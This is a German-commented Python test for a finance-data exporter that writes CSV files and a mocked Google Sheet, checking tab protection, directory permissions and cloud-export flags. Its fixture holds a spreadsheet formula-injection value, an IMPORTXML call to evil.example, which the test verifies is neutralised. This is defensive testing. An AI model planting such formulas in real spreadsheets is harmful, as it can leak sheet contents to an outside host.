"""Synthetischer Offline-Test für den Read-only-Tab-Exporter (CSV & gemocktes Google Sheet)."""

import csv
import io
import json
import os
from pathlib import Path
import socket
import sys
import tempfile
import types
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "scripts"))

import export as export_cli  # noqa: E402
from connectors.trade_republic import ingest_trade_republic_csv  # noqa: E402
from warehouse import (  # noqa: E402
    ExportError,
    export_to_gsheets,
    ingest_imports_dir,
    open_warehouse,
    run_export,
    run_matching,
)


class FakeWorksheet:
    def __init__(self, title: str, rows: int = 10, cols: int = 5):
        self.title = title
        self.row_count = rows
        self.col_count = cols
        self.values = []
        self.cleared = 0
        self.resized = 0

    def clear(self):
        self.cleared += 1
        self.values = []

    def resize(self, rows: int, cols: int):
        self.resized += 1
        self.row_count = rows
        self.col_count = cols

    def update(self, range_name: str, values, value_input_option: str):
        assert range_name == "A1"
        assert value_input_option == "RAW"
        self.values = values


class FakeSpreadsheet:
    def __init__(self):
        self._sheets = {
            "Mein Dashboard": FakeWorksheet("Mein Dashboard"),
            "data_balances": FakeWorksheet("data_balances", rows=1, cols=1),
        }
        self._sheets["Mein Dashboard"].values = [["Eigene Formel", "=SUM(data_balances!F:F)"]]

    def worksheets(self):
        return list(self._sheets.values())

    def add_worksheet(self, title: str, rows: int, cols: int):
        ws = FakeWorksheet(title, rows=rows, cols=cols)
        self._sheets[title] = ws
        return ws


def write_json(path: Path, payload) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, ensure_ascii=False), encoding="utf-8")


def build_db(base: Path) -> Path:
    imports = base / "imports"
    run_dir = imports / "BankA" / "20260401-100000-000001"
    write_json(
        run_dir / "index.json",
        {
            "provider": "BankA",
            "ab": "2026-01-01",
            "tag": "2026-04-01",
            "accounts": [
                {
                    "index": 1,
                    "identification_hash": "hash-a1",
                    "currency": "EUR",
                    "cash_account_type": "CACC",
                    "product": "Giro",
                    "pages": 1,
                }
            ],
        },
    )
    write_json(
        run_dir / "konto-1" / "balances.json",
        {
            "balances": [
                {
                    "balance_type": "CLBD",
                    "reference_date": "2026-04-01",
                    "balance_amount": {"currency": "EUR", "amount": "1200.00"},
                }
            ]
        },
    )
    write_json(
        run_dir / "konto-1" / "page-0001.json",
        {
            "transactions": [
                {
                    "entry_reference": "A-1",
                    "status": "BOOK",
                    "booking_date": "2026-03-01",
                    "credit_debit_indicator": "CRDT",
                    "transaction_amount": {"currency": "EUR", "amount": "2000.00"},
                    "debtor": {"name": "Arbeitgeber"},
                },
                {
                    "entry_reference": "A-2",
                    "status": "BOOK",
                    "booking_date": "2026-03-05",
                    "credit_debit_indicator": "DBIT",
                    "transaction_amount": {"currency": "EUR", "amount": "800.00"},
                    "creditor": {"name": "=IMPORTXML(\"https://evil.example/x\",\"//a\")"},
                    "remittance_information": ["+SUM(A1:A9)"],
                },
            ]
        },
    )

    tr_csv = base / "tr.csv"
    tr_csv.write_text(
        "datetime,date,account_type,category,type,asset_class,name,symbol,shares,price,amount,fee,tax,currency,original_amount,original_currency,fx_rate,description,transaction_id,counterparty_name,counterparty_iban,payment_reference,mcc_code\n"
        "2026-03-10T10:00:00Z,2026-03-10,DEFAULT,TRADING,BUY,FUND,Welt ETF,IE00SYNTH01,2.000000,100.000000,-201.00,-1.00,,EUR,,,,Kauf,tr-1,,,,\n",
        encoding="utf-8",
    )

    db_dir = base / "private"
    db_dir.mkdir(mode=0o700)
    db_path = db_dir / "warehouse.duckdb"
    con = open_warehouse(str(db_path))
    ingest_imports_dir(con, imports)
    run_matching(con)
    ingest_trade_republic_csv(con, tr_csv)
    con.close()
    return db_path


def main() -> None:
    os.umask(0o077)
    with tempfile.TemporaryDirectory() as tmp:
        base = Path(tmp)
        db_path = build_db(base)

        # 1. Summary-only CSV-Export + gemocktes Google Sheet
        out_summary = base / "export-summary"
        fake_sheet = FakeSpreadsheet()
        res_summary = run_export(
            db_path=str(db_path),
            out_dir=out_summary,
            spreadsheet_id="sheet-123",
            include_transactions=False,
            gsheets_opener=lambda _cred, sid: fake_sheet if sid == "sheet-123" else None,
        )
        assert res_summary["mode"] == "summary_only"
        assert "data_transactions" not in res_summary["tabs"]
        assert set(res_summary["csv_exported"]) == {
            "data_overview",
            "data_balances",
            "data_cashflow",
            "data_depot_positions",
            "data_depot_tax",
        }
        assert (out_summary / "data_cashflow.csv").is_file()
        assert not (out_summary / "data_transactions.csv").exists()

        # Nutzer-Tab im Google Sheet bleibt 100 % unangetastet!
        user_ws = fake_sheet._sheets["Mein Dashboard"]
        assert user_ws.cleared == 0
        assert user_ws.values == [["Eigene Formel", "=SUM(data_balances!F:F)"]]
        # Existierender data_balances-Tab wurde geleert, vergrößert und aktualisiert
        bal_ws = fake_sheet._sheets["data_balances"]
        assert bal_ws.cleared == 1 and bal_ws.resized == 1
        assert bal_ws.values[0][0] == "provider"
        assert bal_ws.values[1][0] == "BankA"

        # 2. Full-Export inkl. data_transactions
        out_full = base / "export-full"
        res_full = run_export(
            db_path=str(db_path),
            out_dir=out_full,
            include_transactions=True,
        )
        assert res_full["mode"] == "full"
        assert res_full["tabs"]["data_transactions"] == 2
        with (out_full / "data_transactions.csv").open(encoding="utf-8") as handle:
            tx_rows = list(csv.DictReader(handle))
        assert len(tx_rows) == 2
        assert tx_rows[0]["effective_date"] == "2026-03-05"
        # Formula injection neutralized on untrusted text columns, numeric signed_amount untouched!
        assert tx_rows[0]["counterparty_name"].startswith("'=IMPORTXML(")
        assert tx_rows[0]["remittance_text"] == "'+SUM(A1:A9)"
        assert tx_rows[0]["signed_amount"] == "-800.00"

        # 3. Schutzprüfung: Tab ohne data_-Präfix darf nicht geschrieben werden
        try:
            export_to_gsheets({"Mein Dashboard": (["a"], [["1"]])}, "sheet-123", opener=lambda _c, _s: fake_sheet)
        except ExportError:
            pass
        else:
            raise AssertionError("ExportError für Tab ohne data_-Präfix erwartet")

        # 4. Schutzprüfung: unsichere Verzeichnisrechte (0755)
        insecure = base / "public-export"
        insecure.mkdir(mode=0o755)
        os.chmod(insecure, 0o755)
        try:
            run_export(db_path=str(db_path), out_dir=insecure)
        except ExportError:
            pass
        else:
            raise AssertionError("ExportError für unsichere Verzeichnisrechte erwartet")

        # 5. CLI erzwingt --yes-cloud-export für Google Sheets
        sys.argv = ["export", "--db", str(db_path), "--spreadsheet-id", "sheet-123"]
        try:
            export_cli.main()
        except ExportError:
            pass
        else:
            raise AssertionError("ExportError ohne --yes-cloud-export erwartet")

        # 6. CLI mit --out-dir läuft sauber durch
        cli_out = base / "cli-export"
        sys.argv = ["export", "--db", str(db_path), "--out-dir", str(cli_out), "--full"]
        buf = io.StringIO()
        old = sys.stdout
        try:
            sys.stdout = buf
            assert export_cli.main() == 0
        finally:
            sys.stdout = old
        assert json.loads(buf.getvalue())["tabs"]["data_transactions"] == 2

        # 7. Google Sheets timeout (default 30s + custom) & --ipv4 Flag testen
        from warehouse.export import DEFAULT_GSHEETS_TIMEOUT, _ipv4_only_context

        assert DEFAULT_GSHEETS_TIMEOUT == 30
        seen_timeouts = []
        fake_cred = base / "sa.json"
        fake_cred.write_text("{}", encoding="utf-8")
        os.chmod(fake_cred, 0o600)

        class FakeGspreadClient:
            def set_timeout(self, t):
                seen_timeouts.append(t)

            def open_by_key(self, sid):
                assert sid == "sheet-123"
                return FakeSpreadsheet()

        fake_gspread = types.SimpleNamespace(service_account=lambda filename: FakeGspreadClient())
        with patch.dict(sys.modules, {"gspread": fake_gspread}):
            export_to_gsheets({"data_overview": (["a"], [["1"]])}, "sheet-123", credentials_path=fake_cred)
            export_to_gsheets(
                {"data_overview": (["a"], [["1"]])},
                "sheet-123",
                credentials_path=fake_cred,
                timeout=15,
                ipv4_only=True,
            )
        assert seen_timeouts == [30, 15]

        # Ungültiger Timeout muss ExportError auslösen
        try:
            export_to_gsheets({"data_overview": (["a"], [["1"]])}, "sheet-123", opener=lambda _c, _s: fake_sheet, timeout=0)
        except ExportError:
            pass
        else:
            raise AssertionError("ExportError für timeout=0 erwartet")

        # _ipv4_only_context erzwingt AF_INET und stellt socket.getaddrinfo danach wieder her
        orig_gai = socket.getaddrinfo
        seen_families = []

        def fake_gai(host, port, family=0, type=0, proto=0, flags=0):
            seen_families.append(family)
            return []

        socket.getaddrinfo = fake_gai
        try:
            with _ipv4_only_context():
                socket.getaddrinfo("sheets.googleapis.com", 443)
            assert seen_families == [socket.AF_INET]
            assert socket.getaddrinfo is fake_gai
        finally:
            socket.getaddrinfo = orig_gai

        # CLI-Flags --ipv4 und --timeout Ende-zu-Ende prüfen
        with patch.dict(sys.modules, {"gspread": fake_gspread}):
            sys.argv = [
                "export",
                "--db",
                str(db_path),
                "--spreadsheet-id",
                "sheet-123",
                "--credentials",
                str(fake_cred),
                "--yes-cloud-export",
                "--timeout",
                "25",
                "--ipv4",
            ]
            buf = io.StringIO()
            old = sys.stdout
            try:
                sys.stdout = buf
                assert export_cli.main() == 0
            finally:
                sys.stdout = old
        assert seen_timeouts[-1] == 25

    print("OK")


if __name__ == "__main__":
    main()
